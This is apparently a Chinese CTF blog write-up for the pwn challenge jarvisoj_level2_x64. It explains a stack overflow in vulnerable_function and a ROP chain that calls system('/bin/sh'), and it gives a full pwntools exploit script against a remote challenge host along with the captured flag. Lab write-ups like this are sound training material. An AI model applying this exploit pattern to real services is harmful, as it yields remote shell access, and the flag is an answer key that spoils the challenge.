---
title: jarvisoj_level2_x64 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2text
  - ROP
categories:
  - - CTF题解
    - Pwn
date: 2026-12-06 20:13:21
---


# jarvisoj_level2_x64 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | Jarvis OJ（level2_x64） |
| Arch | `amd64-64-little` |
| RELRO | `No RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x3fe000)` |
| Stripped | `No` |
| libc | Ubuntu GLIBC 2.23-0ubuntu11.3 |
| 远端 | `f5d7e9af26a38ad43a9ba36e.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  vulnerable_function(a1: argc, a2: argv, a3: envp);
  return system(command: "echo 'Hello World!'");
}
```

一眼丁真，`vulnerable_function` 一眼就有问题，

```c
ssize_t vulnerable_function()
{
  _BYTE buf[128]; // [rsp+0h] [rbp-80h] BYREF

  system(command: "echo Input:");
  return read(fd: 0, buf, nbytes: 0x200u);
}
```

buf 只有 128 字节，但是 read 却读取 512 字节，有栈溢出。

同时发现，题目中有 system 函数，但是当前没有找到 `/bin/sh` 字符串，这是出题人将 `/bin/sh` 放到其他地方去了，一般来说是写成全局变量了。

Shift + F12 打开字符串视图，Ctrl + F 搜索，就可以找到

![image-20261206204343734](jarvisoj-level2-x64/image-20261206204343734.webp)

## 0x02 利用

由于没有成形的 `system("/bin/sh")`，我们需要自行构造 ROP 链进行调用，因为这是 64 位程序，前六个参数使用寄存器传参，我们需要给 system 函数传入 `"/bin/sh"` 这个参数即可。

偏移是 `0x80`（buf）+ `8`（saved rbp）= **0x88**。`pop rdi; ret` 在 `0x4006b3`，`/bin/sh` 在 `0x400a90`（`.rodata`，`.data` 里还有一份 `0x600a90`，用哪份都行）。

`system` 这里跳的是 `0x400603`，那是 `vulnerable_function` 里 `call system@plt` 那条指令的地址，跳进去就少一次跳转；跳 `system@plt`（`0x4004c0`）也一样。

链条：`b'a' * 0x88 + p64(POP_RDI) + p64(SH) + p64(SYSTEM)`。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='amd64', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './jarvisoj_level2_x64'
e = ELF('./jarvisoj_level2_x64')
libc = e.libc
# libc = ELF('')
host = "127.0.0.1"
port = 9999
if args['RE']:
    io = remote("f5d7e9af26a38ad43a9ba36e.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="f5d7e9af26a38ad43a9ba36e.tcp-ctf2.dasctf.com")
else:
    io = process('./jarvisoj_level2_x64')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))

def main():
    SH = 0x400A90
    PADDING = 0x80 + 0x8
    SYSTEM = 0x400603
    POP_RDI = 0x00000000004006b3

    paylaod = b'a' * PADDING + p64(POP_RDI) + p64(SH) + p64(SYSTEM)

    sla(b"Input", paylaod)

if __name__ == "__main__":
    main()
    ti()
```

## 0x04 Flag

```
CTF2{9049866d-63a1-4d1f-921c-aaed08937fcd}
```
